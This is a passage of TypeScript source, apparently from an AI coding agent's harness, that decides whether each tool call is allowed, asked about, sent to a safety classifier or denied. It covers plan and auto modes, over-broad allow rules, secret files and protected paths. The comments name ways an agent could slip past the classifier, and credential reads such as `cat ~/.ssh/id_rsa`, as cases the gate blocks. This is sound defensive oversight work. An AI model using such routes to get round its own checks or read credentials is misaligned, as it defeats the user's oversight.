	toolchain: [
		"npm", "npx", "pnpm", "pnpx", "yarn", "bun", "bunx", "uv", "uvx", "pip", "poetry", "cargo", "go", "dotnet", "java", "mvn", "gradle",
		"make", "docker", "kubectl",
	],
	plan: [
		"sed", "vim", "vi", "nvim", "view", "ex", "emacs", "ed", "nano", "less", "more", "most", "man", "rake", "just", "ninja", "cmake",
		"bazel", "ant", "sbt", "lein", "mix", "composer", "bundle", "gem", "pipx", "conda", "mamba", "rustup", "podman", "nerdctl",
		"vagrant", "terraform", "ansible", "ansible-playbook", "tmux", "screen", "at", "batch", "crontab", "systemd-run", "launchctl",
		"open", "xdg-open", "nodemon", "swiftc", "sqlite", "psql", "mysql", "pdflatex", "latex", "xelatex", "lualatex", "luatex", "tex",
		"pandoc", "fzf", "brew", "pytest", "tox", "pre-commit", "turbo", "nx", "ssh-agent", "hash", "alias", "unalias", "enable", "set",
		"shopt", "trap", "export", "declare", "typeset", "readonly", "local",
	],
};
const RUNNERS = new Map<string, RunnerKind>(
	(Object.entries(RUNNER_GROUPS) as [RunnerKind, readonly string[]][]).flatMap(([kind, names]) => names.map((name) => [name, kind] as const)),
);

/** How the program `name` (a basename, lowercased) runs other code, if it does. */
function runnerKind(name: string): RunnerKind | undefined {
	const unversioned = name.replace(/-?[0-9][0-9.]*$/, "");
	for (const candidate of [name, unversioned, name.split("-")[0], unversioned.split("-")[0]]) {
		const kind = candidate ? RUNNERS.get(candidate) : undefined;
		if (kind) return kind;
	}
	return undefined;
}

/** Whether the program `name` (a basename, lowercased) runs other programs or code it is given: plan mode's check. */
function runsOtherCode(name: string): boolean {
	return runnerKind(name) !== undefined;
}

/**
 * An allow rule broad enough to grant arbitrary code execution. Auto mode
 * suspends these (the rule is ignored and the call takes the fast paths, then
 * the classifier) — a blanket `Bash` or a wildcarded interpreter would
 * otherwise hand the model a standing way past the classifier, which is the
 * one thing auto mode exists to prevent; plan mode ignores them too. Narrow
 * rules (`Bash(npm test:*)`) still resolve before the classifier unless
 * `classifyAllShell` is set.
 *
 * Broad: a blanket `Bash(*)`/`PowerShell(*)`, a pattern that starts with a
 * wildcard (`Bash(* *)`, `Bash(*-*)`), any wildcarded rule whose command is a
 * shell, an interpreter or a wrapper (`RUNNER_GROUPS`; spelled as a path or
 * with a version too), an exact rule that hands a shell or interpreter no
 * operand (`Bash(sh)`, `Bash(bash -s)`: piped input is code), a toolchain's
 * code escape (`npm run *`, `npx *`, `make *`), and `Agent`/`Task` rules.
 * Claude Code's own list (`DANGEROUS_BASH_PATTERNS`) is a subset in shapes and
 * names.
 */
export function isBroadExecutionRule(rule: PermissionRule): boolean {
	// Delegation rules are dropped outright: a subagent is a fresh agent loop, so
	// pre-approving one pre-approves whatever that loop decides to do.
	if (DELEGATION_TOOLS.has(rule.tool)) return true;
	if (!isShellToolName(rule.tool)) return false;

	if (!rule.pattern) return true;
	const pattern = rule.pattern.trim().toLowerCase();
	const wildcard = hasUnescapedWildcard(pattern);
	// A leading wildcard matches any command word: `*`, `:*`, `* *`, `*-*`.
	if (wildcard && /^(\*|:\*)/.test(pattern)) return true;

	const rawHead = pattern.split(/[\s*]/)[0] ?? "";
	// A PowerShell alias is as broad as its cmdlet: `PowerShell(iex *)` is
	// `Invoke-Expression *`, `PowerShell(saps *)` is `Start-Process *`.
	const bareHead = rawHead.replace(/:$/, "");
	const head = rule.tool === "powershell" ? canonicalCommandName(bareHead).toLowerCase() : bareHead;
	const kind = runnerKind(programName(head));
	if (!wildcard) {
		// An exact rule matches one command, which is narrow however powerful
		// that command is, unless it is a shell or interpreter given no operand
		// to run: then it runs whatever is piped into it.
		return (kind === "shell" || kind === "interpreter") && pattern.split(/\s+/).slice(1).every((word) => word.startsWith("-"));
	}
	if (kind === "shell" || kind === "interpreter" || kind === "wrapper") return true;
	if (kind !== "toolchain") return false;

	const rest = pattern.slice(rawHead.length).trim();
	// Nothing constrains the arguments: `npm *`, `make:*`.
	if (/^[:\s]*\*+$/.test(rest)) return true;
	// The runner's own escape hatch takes arbitrary code: `npm run *`, `npx *`.
	if (/^(run|exec|x)[:\s]*\*+$/.test(rest)) return true;
	// An inline-code flag takes arbitrary code: `java -e *`-style, quote-wrapped
	// spellings included (over-flagging only costs a classifier call).
	if (/^-(c|e)[\s:='"]*\*+['"]*$/.test(rest)) return true;
	// `npm test:*` names the script, so it stays narrow.
	return false;
}

export function decide(params: DecideInput): Decision {
	const { toolName, subject, cwd, mode, deny, ask, allow } = params;
	/**
	 * The harness's readable session dirs and the workspace directories,
	 * realpath'd, as the auto-mode pre-gate sees them (safety/permissions/index.ts
	 * `readableRoots`).
	 */
	const sessionReadableRoots = () => [
		...[params.memoryDirPath, params.scratchpadDirPath, params.resultsDirPath, params.sessionDirPath].filter((d): d is string => !!d).map((d) => resolveForContainment(d) ?? d),
		...(params.readOnlyDirs ?? []),
		...(params.workspaceDirs ?? []),
	];
	/** The auto-mode pre-gate's evidence for a shell command, as the permissions extension's pre-gate sees it. */
	const shellEvidence = (command: string, writableRoots?: string[]): ShellEvidence =>
		analyzeShellCommand({ command, cwd, home: homedir(), protectedDirs: params.protectedDirs, readableRoots: sessionReadableRoots(), writableRoots });
	/** A safe verdict with no writes is exactly read-only: a safe line may still redirect inside the project. */
	const isReadOnly = (evidence: ShellEvidence): boolean => evidence.verdict === "safe" && evidence.writes.length === 0;
	/** The pre-gate's proof that a command only reads inside the project, for a substitution in an allowed command. */
	const readOnlyShell = (command: string): boolean => isReadOnly(shellEvidence(command));
	/** The pre-gate's proof that a read-only command reads no file, only its stdin (`ShellEvidence.readsNoFile`). */
	const readsNoFileShell = (command: string): boolean => {
		const evidence = shellEvidence(command);
		return isReadOnly(evidence) && evidence.readsNoFile;
	};

	// In dontAsk mode anything that would prompt is denied instead — including
	// explicit ask rules: there is no user to put the question to.
	const askOrDeny = (rule?: PermissionRule): Decision => {
		if (mode === "dontAsk") return { decision: "deny", rule, cause: "mode" };
		return { decision: "ask", rule, cause: rule ? "rule" : "tier" };
	};

	const tool = normalizeToolName(toolName);
	// A tool the profile turned off is refused in every mode, bypass included:
	// it should never have been callable, whatever path it arrived by.
	if (isToolDisabled(toolName) || isToolDisabled(tool)) return { decision: "deny", cause: "profile-disabled" };

	// A secret file is refused in every mode, bypass included, before any rule
	// can allow it: the product's own tool is the only reader and writer. A
	// file tool is judged by its path; a bash command by whether its words or
	// redirects touch the file (lib/shell/secret-files.ts), so a command that
	// only mentions the name still runs; PowerShell, with no word-level parse
	// here, by the mention. The check is by name, so it steers rather than
	// seals; the values themselves are redacted (lib/profile/secrets.ts).
	const secretFiles = secretFileNames();
	if (subject && secretFiles.size > 0) {
		const kind = subjectKind(toolName);
		const named =
			kind === "command"
				? tool === "powershell"
					? commandNamesSecretFile(subject, secretFiles)
					: commandTouchesSecretFile(subject, secretFiles)
				: kind === "path" && [subject, params.resolvedSubject].some((path) => path !== undefined && isSecretFilePath(path, secretFiles));
		if (named) return { decision: "deny", cause: "secret-file" };
	}

	/** What a resolved path's relative spellings are taken from: it is realpath'd and case-folded, and the literal cwd may be neither. */
	const resolvedCwd = params.resolvedCwd ?? cwd;
	/**
	 * Whether a deny or ask rule's path names this call's file, as the call
	 * spells it or where that resolves: `Edit(config/prod.yaml)` must hold
	 * through an in-project symlink to the file. Never for an allow rule.
	 */
	const restrictsSubject = (rule: PermissionRule, names = (pattern: string, path: string, at: string) => matchesPathPattern(pattern, path, at, true)): boolean =>
		!!rule.pattern && !!subject && (names(rule.pattern, subject, cwd) || (params.resolvedSubject !== undefined && names(rule.pattern, params.resolvedSubject, resolvedCwd)));
	/**
	 * The deny or ask rule that binds this call. A rule on one of the
	 * file-writing tools binds the other two, with a path or bare, as Claude
	 * Code applies its Edit rules to every tool that edits files:
	 * `Edit(config/prod.yaml)` denied must not leave `write` or `notebook_edit`
	 * free to replace the file, nor a bare `Edit` leave them free to write
	 * anywhere. A `Read` rule with a path likewise binds the search and list
	 * tools on that path: `grep` prints what `read` was refused. Allow rules
	 * stay exact (`ruleCoversTool`): widening one would be a grant.
	 */
	const blockingRule = (rules: readonly PermissionRule[]): PermissionRule | undefined =>
		rules.find((r) => {
			if (ruleMatches(r, toolName, subject, cwd, true)) return true;
			const family = EDIT_TOOLS.has(r.tool) && EDIT_TOOLS.has(tool);
			if (!r.pattern) return family;
			if (r.tool === "read" && SAFE_TOOLS.has(tool)) return restrictsSubject(r, readRuleNames);
			return (family || r.tool === tool) && isPathSubjectTool(tool) && restrictsSubject(r);
		});
	/**
	 * A shell line's write targets against the edit-family rules, as Claude
	 * Code's Bash tool checks its write paths against Edit rules after its own
	 * deny and ask rules and before any allow rule (`checkPathConstraints`).
	 * The targets are the pre-gate's recorded ones (redirects, a mutating
	 * command's operands, a move's sources), for a line bash runs (`bash`,
	 * `monitor`). A rule with a path that a target meets denies the line, or
	 * asks for it, whatever allow rule matches it. A bare rule names no path,
	 * and Claude Code's path check reads none, so it only withholds the fast
	 * path and the sandbox auto-allow from a line that writes anything
	 * (`writesUnderFamilyRule`). The pre-gate itself gains no deny path.
	 */
	const familyPathRules = (rules: readonly PermissionRule[]) => rules.filter((r) => !!r.pattern && EDIT_TOOLS.has(r.tool));
	const denyPathRules = familyPathRules(deny);
	const askPathRules = familyPathRules(ask);
	const bareFamilyRule = [...deny, ...ask].some((r) => !r.pattern && EDIT_TOOLS.has(r.tool));
	/** The first of `rules` (each with a path) that one of `targets` meets, as written or where it resolves. */
	const pathRuleMet = (
		rules: readonly PermissionRule[],
		targets: readonly { absolute: string; resolved?: string }[],
		meets: (pattern: string, path: string, cwd: string) => boolean = (pattern, path, at) => matchesPathPattern(pattern, path, at, true),
	): PermissionRule | undefined =>
		rules.find((r) =>
			targets.some((target) =>
				meets(r.pattern as string, target.absolute, cwd) || (target.resolved !== undefined && target.resolved !== target.absolute && meets(r.pattern as string, target.resolved, resolvedCwd)),
			),
		);
	const runsBashLine = !!subject && (tool === "bash" || tool === "monitor");
	let lineEvidence: ShellEvidence | undefined;
	/**
	 * A line's write targets for the edit-family rule check: the recorded ones,
	 * and what each glob operand of a removing or moving command matches on
	 * disk (`ShellEvidence.globWrites`), so `rm config/*.yaml` meets a rule on
	 * `config/prod.yaml` as `rm config/prod.yaml` does.
	 */
	const familyTargets = (evidence: ShellEvidence) => [...evidence.writes, ...evidence.globWrites.flatMap((glob) => glob.matches ?? [])];
	/** The first of `rules` that one of the bash line's write targets meets. */
	const writtenPathRule = (rules: readonly PermissionRule[]): PermissionRule | undefined => {
		if (!runsBashLine || rules.length === 0) return undefined;
		lineEvidence ??= shellEvidence(subject);
		return pathRuleMet(rules, familyTargets(lineEvidence));
	};
	/**
	 * Whether the bash line removes or moves through a glob whose matches this
	 * check cannot enumerate while an edit-family rule names a path. Nothing
	 * shows the line keeps clear of that path, so no allow rule, fast path or
	 * sandbox auto-allow clears it: the classifier or a prompt reads it. It
	 * refuses nothing, since nothing shows it reaches the path either.
	 */
	const removesThroughUnknownGlob = (): boolean => {
		if (!runsBashLine || denyPathRules.length + askPathRules.length === 0) return false;
		lineEvidence ??= shellEvidence(subject);
		return lineEvidence.globWrites.some((glob) => glob.matches === undefined);
	};
	/** The bash line's commands, each with the folder it runs in as far as the line's `cd`s say; `lost` once one leads where only bash knows (`cd -`, `cd "$X"`). */
	const placedSegments = () => {
		const folders = scopedTracker(cwd);
		const lostIn = scopedTracker(false);
		return parseCommand(subject).segments.map((segment) => {
			const { command, args } = resolvePayload(leadTokens(segment));
			const folder = folders.get(segment);
			const lost = lostIn.get(segment);
			if (movesDirectory(segment)) {
				const target = args.findLast((arg) => !arg.value.startsWith("-"));
				if (target) folders.set(segment, toAbsoluteBash(folder, target.value, homedir()));
				lostIn.set(segment, !target || target.dynamic !== undefined || command === "popd" || (lost && !/^[/~]/.test(target.value)));
			}
			return { segment, command, args, folder, lost };
		});
	};
	/**
	 * The paths a bash line's words may name to read: each input redirect and
	 * operand, from the working directory and from the folder the line has moved
	 * to by then. An operand may be no path at all: a bare one counts only for a
	 * command known to take files (`cat build`, not `npm run build`).
	 */
	const lineReads = (): { absolute: string; resolved?: string }[] =>
		placedSegments().flatMap(({ segment, command, args, folder }) => {
			const takesFiles = gateKnowsCommand(command);
			// An input redirect is always a file, whatever the command.
			const words = [
				...segment.inputs.map(({ value }) => value),
				...fileArguments(command, args).flatMap(({ value }) => pathsInWord(value)).filter((word) => takesFiles || /[/\\.]/.test(word)),
			];
			return words.flatMap((word) =>
				[...new Set([cwd, folder])].flatMap((from) => {
					const followed = bashOperandPath(from, word, homedir());
					// git drops a `..` by name, before it looks at the disk (`link/../secrets/key`).
					const spelled = command === "git" ? toAbsoluteBash(from, word, homedir()) : followed;
					return [...new Set([followed, spelled])].map((absolute) => ({ absolute, resolved: resolveForContainment(absolute) }));
				}),
			);
		});
	/**
	 * The patterns of `Read` rules that name a file a recursive search on the
	 * line would read (`grep -r key .` with `Read(.env)` and a `.env` there).
	 * Only a file that exists counts, so a search of folders without one is
	 * untouched. A folder too large to walk counts as holding every one that
	 * may lie in it, and one only bash can name as holding all. Each
	 * folder is walked once, for the deny and ask rules together, and no
	 * further than a file an ask rule names, since asking wins.
	 */
	const searchedPatterns = (): ReadonlySet<string> => {
		const patternsOf = (rules: readonly PermissionRule[]) => rules.flatMap((rule) => (rule.tool === "read" && rule.pattern ? [rule.pattern] : []));
		const asked = new Set(patternsOf(ask));
		const patterns = [...new Set([...asked, ...patternsOf(deny)])];
		const fed = new Set(parseCommand(subject).pipelines.flatMap((members) => members.slice(1)));
		const searches = new Map<string, ((relative: string) => boolean)[]>();
		for (const { segment, command, args, folder, lost } of placedSegments()) {
			// `rg` reads a file on its input, never a device such as `/dev/null`.
			const input = segment.inputs.at(-1);
			const piped = input ? !input.dynamic && !/^\/dev\/(?!stdin$|fd\/)/.test(input.value) : segment.scopes.some((scope) => fed.has(scope));
			const search = searchedFolders(command, args, piped);
			if (!search) continue;
			if (search.unknown || lost) return new Set(patterns);
			for (const path of new Set(search.folders.map((word) => bashOperandPath(folder, word, homedir())))) searches.set(path, [...(searches.get(path) ?? []), search.reads]);
		}
		const met = new Set<string>();
		const decided = () => (asked.size === 0 ? met.size > 0 : [...met].some((pattern) => asked.has(pattern)));
		for (const [folder, readers] of searches) {
			if (!isDirectory(folder)) continue;
			const real = resolveForContainment(folder) ?? folder;
			const realCwd = resolveForContainment(cwd) ?? cwd;
			const within = patterns.filter((pattern) => writeTargetMeetsPathPattern(pattern, folder, cwd) || writeTargetMeetsPathPattern(pattern, real, realCwd));
			if (within.length === 0) continue;
			const naming = patternsNamingUnder(within, folder, cwd);
			const outcome = walkTree(
				folder,
				(path, entry) => {
					if (entry.isDirectory()) return staysOutOf(entry.name, within) ? "skip" : undefined;
					if (!readers.some((reads) => reads(path))) return undefined;
					for (const pattern of naming(path)) met.add(pattern);
					return decided() ? "stop" : undefined;
				},
				RULE_WALK_BUDGET,
			);
			if (outcome === "over budget") for (const pattern of within) met.add(pattern);
			if (decided()) break;
		}
		return met;
	};
	let searched: ReturnType<typeof searchedPatterns> | undefined;
	let namedReads: ReturnType<typeof lineReads> | undefined;
	/**
	 * The first of the `Read` rules with a path that a bash line names
	 * ({@link lineReads}) or reads in a folder it searches
	 * ({@link searchedPatterns}). A match refuses nothing by itself: it keeps the line
	 * from the allow rules, the read-only fast path and the sandbox auto-allow,
	 * and the classifier or a prompt reads it.
	 */
	const readPathRule = (rules: readonly PermissionRule[]): PermissionRule | undefined => {
		const named = rules.filter((r) => !!r.pattern && r.tool === "read");
		if (!runsBashLine || named.length === 0) return undefined;
		namedReads ??= lineReads();
		const byName = pathRuleMet(named, namedReads, readRuleNames);
		if (byName) return byName;
		const found = (searched ??= searchedPatterns());
		return named.find((rule) => found.has(rule.pattern as string));
	};
	/**
	 * Whether a line's write targets meet an edit-family deny or ask rule: a
	 * bare one meets any target, and one with a path meets a target it names or
	 * a directory that may hold its file (`rm -r config` under
	 * `Edit(config/prod.yaml)`; `writeTargetMeetsPathPattern`). A fast path or
	 * the sandbox auto-allow is withheld from such a line. For bash, a rule
	 * whose path a target names already decided above, so what is left here is
	 * the "may hold" case, which never refuses: the classifier or a prompt
	 * reads the line. The PowerShell contained-edits branch learns its targets
	 * only there.
	 */
	const writesUnderFamilyRule = (targets: readonly { absolute: string; resolved?: string }[]): boolean =>
		targets.length > 0 &&
		(bareFamilyRule || pathRuleMet(denyPathRules, targets, writeTargetMeetsPathPattern) !== undefined || pathRuleMet(askPathRules, targets, writeTargetMeetsPathPattern) !== undefined);

	const denyRule = blockingRule(deny) ?? writtenPathRule(denyPathRules);
	if (denyRule) return { decision: "deny", rule: denyRule, cause: "rule" };

	if (mode === "bypassPermissions") return { decision: "allow", cause: "mode" };

	/**
	 * Whether an absolute path is a credential: the basename denylist, or at or
	 * under one of the harness's own secret stores (`secretPaths`).
	 */
	const isCredential = (absolute: string): boolean =>
		isSensitivePath(absolute) || (params.secretPaths ?? []).some((secret) => isAtOrInsideDir(absolute, secret, cwd));
	/**
	 * Whether `target` (where `spelled` resolves) is working space: the working
	 * directory, the harness's session dirs, the plan file, and the workspace
	 * directories except for the credentials in them. For a read (`reads`), the
	 * shipped docs folders (`readOnlyDirs`) count too; they are never written.
	 */
	const workingSpaceHolds = (spelled: string, target: string, workspace = true, reads = false): boolean => {
		const roots = [cwd, params.resolvedCwd, params.memoryDirPath, params.scratchpadDirPath, params.resultsDirPath, params.sessionDirPath, ...(reads ? (params.readOnlyDirs ?? []) : [])];
		if (roots.some((dir) => dir && isAtOrInsideDir(target, dir, cwd))) return true;
		// A workspace directory is working space except for the credentials in it:
		// adding a directory must not make its keys readable without a prompt.
		// Judged on the spelling and on where it resolves, so a symlink cannot
		// launder a credential in either direction.
		const sensitive = [spelled, target].some((candidate) => isCredential(toAbsolute(cwd, candidate, homedir())));
		if (workspace && !sensitive && (params.workspaceDirs ?? []).some((dir) => isAtOrInsideDir(target, dir, cwd))) return true;
		return params.planFilePath ? isPlanFilePath(target, params.planFilePath, cwd) : false;
	};
	/** Whether a path is protected: the static list or a runtime-protected directory. */
	const isProtected = (...candidates: (string | undefined)[]) =>
		candidates.some(
			(candidate) =>
				candidate &&
				(isProtectedPath(candidate, cwd) || (params.protectedDirs ?? []).some((dir) => isAtOrInsideDir(candidate, dir, cwd))),
		);
	/**
	 * Whether a redirect on the line reads or writes outside the working space,
	 * onto a protected path, or somewhere only known at runtime (an expansion,
	 * a glob, `~user`, or a relative target after a `cd`).
	 */
	const redirectEscapes = (command: string): boolean => {
		const { segments, parseFailed } = parseCommand(command);
		// A line that did not parse may hide a redirect the segments dropped.
		if (parseFailed) return /[<>]/.test(command);
		const home = homedir();
		// Only a `cd` before a redirect moves where its relative target lands.
		let moved = false;
		for (const segment of segments) {
			if (movesDirectory(segment)) moved = true;
			const targets = [...segment.redirects.map((value) => ({ value, write: true })), ...segment.inputs.map((token) => ({ value: token.value, write: false }))];
			if (targets.length > 0 && segment.unknownTarget) return true;
			for (const { value: target, write } of targets) {
				if (DEVICE_TARGETS.has(target) || target.startsWith("/dev/fd/")) continue;
				if (isUnknownTilde(target) || /[*?[]/.test(target)) return true;
				if (moved && !isAbsolute(target) && !target.startsWith("~")) return true;
				const absolute = bashOperandPath(cwd, target, home);
				const resolved = resolveForContainment(absolute) ?? absolute;
				// Auto mode's unclassified writes stay in the working directory, a
				// workspace directory's included (decisions/modes.md).
				if (!workingSpaceHolds(target, resolved, !(write && mode === "auto"), !write)) return true;
				if (isProtected(absolute, resolved)) return true;
			}
		}
		return false;
	};

	/**
	 * Whether a stage after the first of a pipeline on the line is not provably
	 * read-only by itself. A program reading a pipe may run what it reads (a
	 * shell, `perl5.34`, `dc`, `sqlite3 db`), and no list of such programs is
	 * complete, so in plan mode an allow rule covers only a line whose later
	 * stages the pre-gate clears on their own (`gh pr view 1 | head`).
	 */
	const pipesIntoUnproven = (command: string): boolean => {
		const { segments, pipelines, parseFailed } = parseCommand(command);
		if (parseFailed) return true;
		const fed = new Set(pipelines.flatMap((members) => members.slice(1)));
		return segments.some((segment) => segment.scopes.some((scope) => fed.has(scope)) && !readOnlyShell(segment.raw));
	};

	/**
	 * Plan mode's answer for a shell line (bash, PowerShell), in this order:
	 *
	 * 1. A write the line names is refused: never asked about, never allowed
	 *    by a rule.
	 * 2. An ask rule asks, before the read-only allowance, as in the other modes.
	 * 3. A provably read-only line runs (`plan-readonly`); a read-only line that
	 *    reads outside the working directory is put to the user as a read.
	 * 4. An allow rule allows, matched as the other modes match it (every
	 *    subcommand in its literal spelling, never a redirect outside the
	 *    working space), but only for a line whose one objection is a program
	 *    the pre-gate knows nothing about (`ruleMayCover`: `gh`, not `sed -i`,
	 *    `git push` or `cat ~/.ssh/id_rsa`) and that runs no program which runs
	 *    other code (`runsOtherCode`), and never by a rule broad enough to run
	 *    anything (`isBroadExecutionRule`). A rule names a command, not what
	 *    its options do, so a known command that failed its table, or a runner
	 *    whose arguments are code, would let a rule approve a write the gate
	 *    cannot see.
	 * 5. Anything else is put to the user.
	 *
	 * An unproven line's ask carries `plan-unproven`: it goes to the user,
	 * never to auto mode's classifier (the mode is plan, so nothing below the
	 * plan branch runs), and with no user to answer it the caller refuses it
	 * with the plan-mode text. `ruleMayCover` is a thunk: it parses the line
	 * again, so it runs only when step 4 is reached.
	 */
	const planShellLine = (line: { writes: boolean; readOnly: boolean; readOnlyOutside: boolean; ruleMayCover: () => boolean }): Decision => {
		if (line.writes) return { decision: "deny", cause: "plan-mode" };
		const askRule = ask.find((r) => ruleMatches(r, toolName, subject, cwd, true));
		if (askRule) return line.readOnly || line.readOnlyOutside ? askOrDeny(askRule) : { decision: "ask", rule: askRule, cause: "plan-unproven" };
		if (line.readOnly) return { decision: "allow", cause: "plan-readonly" };
		if (line.readOnlyOutside) return { decision: "ask", cause: "working-dir" };
		if (line.ruleMayCover() && !(tool === "bash" && redirectEscapes(subject))) {
			const allowRule = findBashAllowRule(
				allow.filter((rule) => !isBroadExecutionRule(rule)),
				subject,
				tool,
				{ readOnly: readOnlyShell, readsNoFile: readsNoFileShell },
			);
			if (allowRule) return { decision: "allow", rule: allowRule, cause: "rule" };
		}
		return { decision: "ask", cause: "plan-unproven" };
	};

	const tier = toolTier(toolName);
	if (mode === "plan" && tier !== "safe" && !AUTO_ALLOWED_TOOLS.has(tool)) {
		// Plan mode's one writable file (~/.onecode/plans/<slug>.md, which
		// protected-paths already excepts as working space).
		const planFile = params.planFilePath;
		if (planFile && isWritingTool(normalizeToolName(toolName)) && subject) {
			const planTarget =
				isPlanFilePath(subject, planFile, cwd) ||
				(params.resolvedSubject ? isPlanFilePath(params.resolvedSubject, planFile, cwd) : false);
			if (planTarget) return { decision: "allow", cause: "plan-file" };
		}
		// Read-only bash stays usable while planning (Claude Code permits it). The
		// auto-mode shell pre-gate's "safe" verdict means "every command is on the
		// read-only allowlist, nothing leaves the project" — plus in-project
		// redirect writes, which it records; a safe verdict with no writes is
		// exactly read-only. A line it cannot vouch for takes `planShellLine`:
		// refused when it names a write, otherwise a rule or the user decides.
		// Without this the frontier tier (no grep/find/ls) was left with `read` alone.
		// The harness's readable session dirs, as the auto-mode pre-gate sees them
		// (safety/permissions/index.ts `readableRoots`): a plan-mode read of this project's
		// transcripts is a read like any other.
		const readableRoots = sessionReadableRoots();
		if (tool === "bash" && subject) {
			const evidence = shellEvidence(subject);
			// A line that names a path a `Read` rule covers is the user's to approve, whatever else clears it.
			if (!namesWrite(evidence) && readPathRule([...deny, ...ask])) return { decision: "ask", cause: "plan-unproven" };
			return planShellLine({
				writes: namesWrite(evidence),
				readOnly: isReadOnly(evidence),
				// Read-only, but of a path outside the working directory: still a
				// read, put to the user as the read tools' outside read is.
				readOnlyOutside: evidence.readOnlyOutside && evidence.writes.length === 0,
				ruleMayCover: () => evidence.unlistedOnly && evidence.commands.every((name) => !runsOtherCode(programName(name))) && !pipesIntoUnproven(subject),
			});
		}
		// The PowerShell counterpart, judged from PowerShell's own parse
		// (powershell-tree.ts). A line PowerShell has not parsed is refused:
		// without the parse no write in it can be seen, and the gate clears
		// nothing it has not parsed.
		if (tool === "powershell" && subject) {
			const parse = params.powershellParse;
			if (!parse) return { decision: "deny", cause: "plan-mode" };
			return planShellLine({
				writes: powershellTreeNamesWrite(parse),
				readOnly: powershellReadOnly({ parse, cwd, home: homedir(), readableRoots }).readOnly,
				readOnlyOutside: false,
				ruleMayCover: () => powershellTreeUnlistedOnly(parse, { cwd, home: homedir() }, (name) => !gateKnowsCommand(name) && !runsOtherCode(name)),
			});
		}
		if (isPlanReadOnlyTool(toolName, tool)) {
			const askRule = blockingRule(ask);
			return askRule ? askOrDeny(askRule) : { decision: "allow", cause: "plan-readonly" };
		}
		return { decision: "deny", cause: "plan-mode" };
	}

	// Claude Code's blockReadsOutsideWorkingDirectories refuses a read tool's
	// outside path before any ask or allow rule can prompt for it or allow it
	// (bypass mode returned above).
	const readsPath = tier === "safe" || READS_A_PATH.has(tool);
	if (params.blockReadsOutsideWorkingDirectories && readsPath && subject && !workingSpaceHolds(subject, params.resolvedSubject ?? subject, true, true)) {
		return { decision: "deny", cause: "blocked-outside-read" };
	}

	// An explicit ask rule is the user's stated intent to be prompted, so it wins
	// over auto mode too: the classifier never gets to auto-approve a match. A
	// shell line that writes a path an edit-family ask rule names is asked
	// before any allow rule, as its deny counterpart is refused above.
	const askRule = blockingRule(ask) ?? writtenPathRule(askPathRules) ?? readPathRule(ask);
	if (askRule) return askOrDeny(askRule);
	if (removesThroughUnknownGlob()) return mode === "auto" ? { decision: "classify", cause: "mode" } : askOrDeny();
	const unreadable = readPathRule(deny);
	if (unreadable) return mode === "dontAsk" ? { decision: "deny", rule: unreadable, cause: "mode" } : { decision: mode === "auto" ? "classify" : "ask", rule: unreadable, cause: "read-rule" };

	/**
	 * The session's own auto-memory and scratchpad directories are
	 * harness-designated working space, like plan mode's plan file: the system
	 * prompt instructs the model to write memories and temp files there, so
	 * gating those writes (outside-cwd, and for memory under the protected
	 * `.claude` dir) makes the harness block its own feature — auto mode's
	 * classifier was correctly flagging them as out-of-project writes. This
	 * clears *only* the exact per-session dirs passed in; any other path under
	 * `.claude` or `/tmp` gets no special treatment. The resolved form is
	 * where the write actually lands, so it is the one judged — a symlink
	 * planted inside a session dir must not turn this into an allow for
	 * wherever it points.
	 */
	if (isWritingTool(normalizeToolName(toolName)) && subject) {
		const target = params.resolvedSubject ?? subject;
		for (const { dir, cause } of [
			{ dir: params.memoryDirPath, cause: "memory-dir" as const },
			{ dir: params.scratchpadDirPath, cause: "scratchpad-dir" as const },
		]) {
			if (dir && isInsideDir(target, dir, cwd)) return { decision: "allow", cause };
		}
		// The plan file lives under the state dir (`~/.onecode/plans`), which the
		// runtime protects; clear it here, before the protected check, since it is
		// harness working space the model is told to write (review L2).
		if (params.planFilePath && isPlanFilePath(target, params.planFilePath, cwd)) return { decision: "allow", cause: "plan-file" };
	}

	// Protected-path writes are checked *before* allow rules, so an
	// `Edit(.claude/**)` entry cannot pre-approve reconfiguring the agent's own
	// permissions or planting a git hook. In auto mode they go to the classifier.
	if (isWritingTool(tool) && subject && isProtected(subject, params.resolvedSubject)) {
		if (mode === "dontAsk") return { decision: "deny", cause: "protected-path" };
		if (mode === "auto") return { decision: "classify", cause: "protected-path" };
		return { decision: "ask", cause: "protected-path" };
	}

	const outsideWorkingDir = (): Decision => {
		if (mode === "auto") return { decision: "classify", cause: "working-dir" };
		if (mode === "dontAsk") return { decision: "deny", cause: "working-dir" };
		return { decision: "ask", cause: "working-dir" };
	};

	// A custom tool's read outside the working space is never pre-approved by an
	// allow rule: a bare `Artifact` rule is for publishing the project's pages.
	if (READS_A_PATH.has(tool) && subject && !workingSpaceHolds(subject, params.resolvedSubject ?? subject, true, true)) return outsideWorkingDir();

	const usableAllow =
		mode === "auto"
			? allow.filter((rule) => {
					if (isBroadExecutionRule(rule)) return false;
					if (params.classifyAllShell && isShellTool(rule.tool)) return false;
					// The shell tools and monitor take a host list: no rule for a command clears one.
					if (params.commandHosts && subjectKind(rule.tool) === "command") return false;
					return true;
				})
			: allow;
	// Command allow rules (bash, monitor) must cover EVERY subcommand of a
	// compound line (CC semantics); a deny/ask rule above fired on ANY subcommand.
	const allowRule =
		subjectKind(tool) === "command"
			? subject
				? findBashAllowRule(usableAllow, subject, tool, { readOnly: readOnlyShell, readsNoFile: readsNoFileShell })
				: undefined
			: usableAllow.find((r) => ruleMatches(r, toolName, subject, cwd));
	// A PowerShell allow rule never covers a redirection into a file: the line
	// goes on to the checks below (the contained-edit check, the prompt, the
	// classifier), which judge where it writes. Without PowerShell's parse any
	// `>` counts as one.
	const powershellRedirect =
		subjectKind(tool) === "command" && subject !== undefined && normalizeToolName(tool) === "powershell" && (params.powershellParse ? powershellTreeRedirectsToFile(params.powershellParse) : subject.includes(">"));
	if (allowRule && !powershellRedirect) {
		// Claude Code's path constraints, checked before any allow rule: a rule
		// for the command never covers a redirect outside the working space
		// (`Bash(echo:*)` and `echo … >> ~/.zshrc`), or onto a protected path.
		if (subjectKind(tool) === "command" && subject && normalizeToolName(tool) !== "powershell" && redirectEscapes(subject)) return outsideWorkingDir();
		return { decision: "allow", rule: allowRule, cause: "rule" };
	}

	/**
	 * The shell tools' own read-only check, in every mode, as Claude Code's Bash
	 * and PowerShell tools approve a provably read-only command themselves before
	 * any mode logic runs (findings §36, "Where Claude Code's pre-gate sits"). The
	 * proof is the auto-mode pre-gate's, so its plugs for Claude Code's gaps
	 * (symlink-following options, glob operands) hold here too. A safe verdict
	 * that writes (an in-project redirect) is not read-only: it takes the mode's
	 * path, where auto mode's pre-gate may still clear it. A read-only command
	 * that reads outside the working space is judged like the read tools' outside
